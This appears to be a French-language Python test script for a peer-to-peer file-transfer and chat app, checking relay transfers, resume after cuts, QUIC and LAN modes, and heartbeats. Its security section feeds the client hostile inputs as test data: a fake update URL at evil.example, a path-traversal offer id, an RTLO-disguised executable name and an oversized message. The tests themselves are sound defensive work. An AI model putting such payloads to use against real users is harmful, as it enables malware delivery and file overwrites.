"""Auto-test sans interface : relais + 2 clients, 50 Mo avec SHA256, refus, coupure en plein envoi."""
import hashlib
import os
import queue
import tempfile
import time

import p2p
import transfert
from transfert import Client, Relay

transfert.P2P = transfert.LAN = False  # tests 1-4 : passage par le serveur


def sha(p):
    h = hashlib.sha256()
    with open(p, "rb") as f:
        while b := f.read(1 << 20):
            h.update(b)
    return h.hexdigest()


def wait(q, pred, timeout=30):
    end = time.time() + timeout
    while time.time() < end:
        try:
            m = q.get(timeout=0.5)
        except queue.Empty:
            continue
        if pred(m):
            return m
    raise AssertionError("délai dépassé")


relay = Relay(0, "127.0.0.1").start()
qa, qb = queue.Queue(), queue.Queue()
a = Client("127.0.0.1", relay.port, "Alice", qa.put)
b = Client("127.0.0.1", relay.port, "Bob", qb.put)
dup = Client("127.0.0.1", relay.port, "Alice", lambda m: None)
wait(qa, lambda m: m["t"] == "users" and "Bob" in m["list"] and "Alice (2)" in m["list"])
dup.close()
wait(qb, lambda m: m["t"] == "users" and m["list"] == ["Alice", "Bob"])
print("liste des connectés + pseudo en double : OK")

# reconnexion du même appareil alors que l'ancienne liaison n'est pas encore morte : pas de « (2) »
qp1, qp2 = queue.Queue(), queue.Queue()
dev = "e" * 32
p1 = Client("127.0.0.1", relay.port, "Phone", qp1.put, dev)
wait(qb, lambda m: m["t"] == "users" and "Phone" in m["list"])
p2 = Client("127.0.0.1", relay.port, "Phone", qp2.put, dev)
assert wait(qp2, lambda m: m["t"] == "welcome")["nick"] == "Phone"
wait(qp1, lambda m: m["t"] == "disconnected", 10)  # l'ancienne liaison est fermée par le serveur
time.sleep(0.5)
assert sorted(relay.users) == ["Alice", "Bob", "Phone"], relay.users
p3 = Client("127.0.0.1", relay.port, "Phone", lambda m: None, "f" * 32)  # autre appareil, même pseudo
time.sleep(0.5)
assert "Phone (2)" in relay.users and relay.users["Phone"][0] is not None
p3.close(); p2.close()
wait(qb, lambda m: m["t"] == "users" and "Phone" not in m["list"] and "Phone (2)" not in m["list"])
print("reconnexion du même appareil : reprend sa place, pas de doublon : OK")

# offre en attente, le destinataire s'en va avant d'accepter : l'expéditeur est prévenu (« gone »)
# (avant : l'envoi restait « en attente d'acceptation » pour toujours et n'était jamais renvoyé)
qc = queue.Queue()
c = Client("127.0.0.1", relay.port, "Carl", qc.put)
wait(qa, lambda m: m["t"] == "users" and "Carl" in m["list"])
tmp_offer = tempfile.NamedTemporaryFile(delete=False)
tmp_offer.write(b"x" * 1000); tmp_offer.close()
oid_wait = a.offer("Carl", tmp_offer.name)
wait(qc, lambda m: m["t"] == "offer" and m["id"] == oid_wait)
c.close()
g = wait(qa, lambda m: m["t"] == "gone" and m.get("id") == oid_wait, 10)
assert g["who"] == "Carl", g
assert oid_wait not in relay.offers and oid_wait not in relay.accepted
os.unlink(tmp_offer.name)
print("destinataire parti avant d'accepter : l'expéditeur est prévenu : OK")

# messagerie : aller, retour, destinataire absent
a.chat("Bob", "salut Bob 👋")
m = wait(qb, lambda m: m["t"] == "chat")
assert m["from"] == "Alice" and m["text"] == "salut Bob 👋", m
b.chat("Alice", "x" * 10000)
m = wait(qa, lambda m: m["t"] == "chat")
assert m["from"] == "Bob" and len(m["text"]) == transfert.CHAT_MAX
a.chat("Personne", "allo ?")
assert wait(qa, lambda m: m["t"] == "chat_gone")["who"] == "Personne"
assert transfert.server_id("127.0.0.1", relay.port) == transfert.INSTANCE
assert transfert.server_id("127.0.0.1", 9, timeout=1) is None
info = transfert.local_server_info(relay.port)  # le PC serveur relance un serveur d'une ancienne version
assert info["v"] == transfert.VERSION and info["pid"] == os.getpid() and info["kind"] == "pc", info
assert not transfert.is_phone_server(info)  # un PC passe avant un téléphone pour servir le groupe
assert transfert.is_phone_server({"t": "pong", "id": "x", "kind": "phone"}) and transfert.is_phone_server({"t": "pong", "id": "x"})
print("messagerie + ping serveur : OK")

# photo de profil : transmise aux autres, et aux nouveaux arrivants
import avatar, base64, io
from PIL import Image
pic = os.path.join(tempfile.mkdtemp(), "moi.jpg")
Image.new("RGB", (300, 200), (200, 50, 50)).save(pic)
b64 = avatar.make_avatar(pic)
im = Image.open(io.BytesIO(base64.b64decode(b64)))
assert im.size == (80, 80) and im.mode == "RGBA" and im.getpixel((0, 0))[3] == 0  # coins transparents = rond
a.set_avatar(b64)
m = wait(qb, lambda m: m["t"] == "profile")
assert m["nick"] == "Alice" and m["avatar"] == b64
a.set_avatar("x" * (transfert.AVATAR_MAX + 1))  # trop grosse : ignorée
qc = queue.Queue()
c = Client("127.0.0.1", relay.port, "Carla", qc.put)
m = wait(qc, lambda m: m["t"] == "profile")
assert m["nick"] == "Alice" and m["avatar"] == b64
c.close()
try:
    avatar.make_avatar(__file__)
    raise AssertionError("un .py n'est pas une image")
except OSError:
    pass
print("photo de profil : OK")

import notify
shown = []
assert notify.claim_instance(lambda: shown.append(1), port=5099)
assert not notify.claim_instance(lambda: None, port=5099)  # 2e fenêtre : réveille la 1re et s'arrête
time.sleep(0.5)
assert shown == [1]
print("une seule fenêtre à la fois : OK")

import update
assert update._ver("v1.10.0") > update._ver("1.9.9") > update._ver("") and update.check() is None
print("comparaison des versions : OK")

tmp = tempfile.mkdtemp()
src = os.path.join(tmp, "gros.bin")
with open(src, "wb") as f:
    f.write(os.urandom(50 * 1024 * 1024))

# 1. accepté
oid = a.offer("Bob", src)
off = wait(qb, lambda m: m["t"] == "offer")
assert off["from"] == "Alice" and off["name"] == "gros.bin" and off["id"] == oid
dst = os.path.join(tmp, "recu.bin")
t0 = time.time()
b.accept(off, dst)
wait(qa, lambda m: m["t"] == "progress" and m["state"] == "done")
wait(qb, lambda m: m["t"] == "progress" and m["state"] == "done")
assert sha(src) == sha(dst) and not os.path.exists(dst + ".part")
print(f"50 Mo transférés, SHA256 identique : OK ({time.time() - t0:.1f} s)")

# 2. refusé
oid = a.offer("Bob", src)
off = wait(qb, lambda m: m["t"] == "offer")
b.decline(off["id"], "Alice")
m = wait(qa, lambda m: m["t"] == "decline")
assert m["id"] == oid and oid not in a.pending
print("refus : OK")

# 3. dans l'autre sens (Bob -> Alice)
small = os.path.join(tmp, "petit.txt")
with open(small, "w") as f:
    f.write("salut")
b.offer("Alice", small)
off = wait(qa, lambda m: m["t"] == "offer")
a.accept(off, os.path.join(tmp, "petit_recu.txt"))
wait(qa, lambda m: m["t"] == "progress" and m["state"] == "done")
print("sens inverse : OK")

# 4. coupure en plein envoi -> .part gardé ; renvoi -> reprise à l'octet près
import json, socket
from transfert import send_json
data = os.urandom(10_000_000)
fake = socket.create_connection(("127.0.0.1", relay.port))
send_json(fake, {"t": "hello", "nick": "Coupeur"})
rf = fake.makefile("rb")
cut = os.path.join(tmp, "coupe.bin")


def fake_send(oid, stop=None):
    send_json(fake, {"t": "offer", "id": oid, "to": "Bob", "name": "coupe.bin", "size": len(data)})
    off = wait(qb, lambda m: m["t"] == "offer" and m["id"] == oid)
    b.accept(off, cut)
    while (m := json.loads(rf.readline())).get("t") != "accept":
        pass
    send_json(fake, {"t": "relay", "id": oid, "to": "Bob"})
    d = socket.create_connection(("127.0.0.1", relay.port))
    send_json(d, {"t": "data", "id": oid, "role": "send"})
    d.sendall(data[m["offset"]:stop])
    if stop is None:
        d.shutdown(socket.SHUT_WR)
        d.recv(16)
    d.close()
    return m["offset"], wait(qb, lambda m: m["t"] == "progress" and m["id"] == oid and m["state"] in ("fail", "done"))


off1, m = fake_send("c" * 32, stop=3_000_000)  # ids au format réel (32 hex) : le serveur refuse les autres
assert off1 == 0 and m["state"] == "fail" and os.path.getsize(cut + ".part") == 3_000_000
off2, m = fake_send("d" * 32)
assert off2 == 3_000_000 and m["state"] == "done", (off2, m)
assert open(cut, "rb").read() == data and not os.path.exists(cut + ".part")
print("coupure à 30 % puis reprise à l'octet 3 000 000, fichier identique : OK")
# 5. mode direct pair-à-pair (QUIC)
transfert.P2P = True
big = os.path.join(tmp, "direct.bin")
with open(big, "wb") as f:
    f.write(os.urandom(50 * 1024 * 1024))
a.offer("Bob", big)
off = wait(qb, lambda m: m["t"] == "offer" and m["name"] == "direct.bin")
dst = os.path.join(tmp, "direct_recu.bin")
t0 = time.time()
b.accept(off, dst)
modes = set()
m = wait(qb, lambda m: (m["t"] == "progress" and modes.add(m["info"])) or (m["t"] == "progress" and m["state"] in ("done", "fail")), 120)
assert m["state"] == "done", m
wait(qa, lambda m: m["t"] == "progress" and m["state"] == "done")
assert "direct" in modes and sha(big) == sha(dst), modes
print(f"50 Mo en direct (QUIC), SHA256 identique : OK ({time.time() - t0:.1f} s)")

# 6. direct impossible -> repli automatique sur le serveur
p2p.HANDSHAKE_TIMEOUT = 2
real = p2p.candidates
p2p.candidates = lambda sock: [["192.0.2.1", 9]]  # adresse injoignable
a.offer("Bob", src)
off = wait(qb, lambda m: m["t"] == "offer" and m["name"] == "gros.bin")
dst2 = os.path.join(tmp, "repli.bin")
b.accept(off, dst2)
m = wait(qb, lambda m: m["t"] == "progress" and m["state"] in ("done", "fail"), 120)
assert m["state"] == "done" and sha(src) == sha(dst2), m
p2p.candidates = real
print("direct impossible -> repli sur le serveur : OK")

# 6b. même Wi-Fi : direct en TCP sur le réseau local (le plus rapide), y compris la reprise d'un envoi coupé
transfert.LAN = True
for name, part in (("lan.bin", 0), ("lan_reprise.bin", 20 * 1024 * 1024)):
    dst = os.path.join(tmp, name)
    if part:
        with open(big, "rb") as f, open(dst + ".part", "wb") as g:
            g.write(f.read(part))  # moitié déjà reçue avant une coupure
    oid = a.offer("Bob", big)
    off = wait(qb, lambda m: m["t"] == "offer" and m["id"] == oid)
    t0 = time.time()
    b.accept(off, dst)
    modes_b, modes_a = set(), set()
    m = wait(qb, lambda m: (m["t"] == "progress" and modes_b.add(m["info"])) or (m["t"] == "progress" and m["state"] in ("done", "fail")), 120)
    assert m["state"] == "done", m
    wait(qa, lambda m: m["t"] == "progress" and m["id"] == oid and (modes_a.add(m["info"]) or m["state"] == "done"))
    assert "direct (Wi-Fi)" in modes_b and "direct (Wi-Fi)" in modes_a and sha(big) == sha(dst), (modes_a, modes_b)
    dt = time.time() - t0
    print(f"50 Mo en direct sur le réseau local{' (reprise à 20 Mo)' if part else ''}, SHA256 identique : OK ({dt:.1f} s, {50 / dt:.0f} Mo/s)")

# 7. accusé de lecture
mid = a.chat("Bob", "tu as vu ?")
m = wait(qb, lambda m: m["t"] == "chat" and m.get("mid") == mid)
b.seen("Alice", [mid, "pas-un-id"])
m = wait(qa, lambda m: m["t"] == "seen")
assert m["from"] == "Bob" and m["ids"] == [mid], m
print("accusé de lecture « Vu » : OK")

# 8. sécurité
import json
import socket
import threading
import update

fake = socket.create_server(("127.0.0.1", 0))


def fake_srv():
    """Faux serveur pirate : essaie d'imposer une mise à jour et des ordres locaux."""
    s, _ = fake.accept()
    transfert.read_line_raw(s)
    for obj in ({"t": "welcome", "nick": "x"}, {"t": "update", "tag": "v9", "url": "http://evil.example/x.exe"},
                {"t": "retarget", "to": ["evil.example", 1]}, {"t": "quit"}, {"t": "offer", "id": "../../x", "size": 1},
                {"t": "chat", "from": "z", "text": "fin"}):
        s.sendall((json.dumps(obj) + "\n").encode())
    time.sleep(3)
    s.close()


threading.Thread(target=fake_srv, daemon=True).start()
qf, got = queue.Queue(), []
victim = Client("127.0.0.1", fake.getsockname()[1], "victime", qf.put)
wait(qf, lambda m: got.append(m["t"]) or m["t"] == "chat")
assert not {"update", "retarget", "quit", "offer"} & set(got), got
victim.close()
try:
    update.install("http://evil.example/x.exe")
    raise AssertionError("mise à jour hors GitHub acceptée")
except OSError:
    pass
assert transfert.safe_file_name("../../photo\u202egpj.exe") == "photogpj.exe"
assert transfert.is_dangerous("photogpj.exe") and not transfert.is_dangerous("photo.jpg")
s = socket.create_connection(("127.0.0.1", relay.port))
transfert.send_json(s, {"t": "hello", "nick": "pirate"})
try:
    s.sendall(b"x" * (transfert.MAX_LINE + 10))  # message géant : connexion coupée, le serveur continue
except OSError:
    pass
s.settimeout(10)
try:
    while s.recv(65536):
        pass
except (ConnectionError, socket.timeout) as e:
    assert not isinstance(e, socket.timeout), "connexion pirate pas fermée"
s.close()
a.chat("Bob", "toujours là")
wait(qb, lambda m: m["t"] == "chat" and m["text"] == "toujours là")
oid = a.offer("Personne", src)
wait(qa, lambda m: m["t"] == "gone" and m["id"] == oid)
assert oid not in relay.offers  # pas de tuyau ouvert vers un absent
print("faux serveur ignoré, mise à jour pirate refusée, nom déguisé nettoyé, message géant sans effet : OK")

# 9. battement de cœur : une ligne morte (sans fermeture) est détectée et on se reconnecte
transfert.KA_EVERY, transfert.KA_DEAD = 0.3, 1.5
qk = queue.Queue()
kev = Client("127.0.0.1", relay.port, "Kevin", qk.put)
time.sleep(1.2)
assert kev.ka_ok, "le serveur ne répond pas aux battements"
s2 = socket.create_connection(("127.0.0.1", relay.port))  # téléphone en veille : c'est le serveur qui relance
transfert.send_json(s2, {"t": "hello", "nick": "veille"})
s2.settimeout(5)
f2 = s2.makefile("rb")
assert any(b'"q"' in f2.readline() for _ in range(10)), "le serveur ne relance pas les clients"
s2.close()
dead = socket.create_server(("127.0.0.1", 0))


def dead_srv():
    s, _ = dead.accept()
    f = s.makefile("rb")
    f.readline()  # hello
    f.readline()  # 1er battement
    s.sendall(b'{"t": "ka"}\n')
    time.sleep(30)  # puis plus rien, sans fermer : comme un tunnel mort


threading.Thread(target=dead_srv, daemon=True).start()
qd = queue.Queue()
Client("127.0.0.1", dead.getsockname()[1], "x", qd.put)
wait(qd, lambda m: m["t"] == "disconnected", 10)
print("battement de cœur : ligne morte détectée -> reconnexion : OK")
print("Tous les tests passent.")
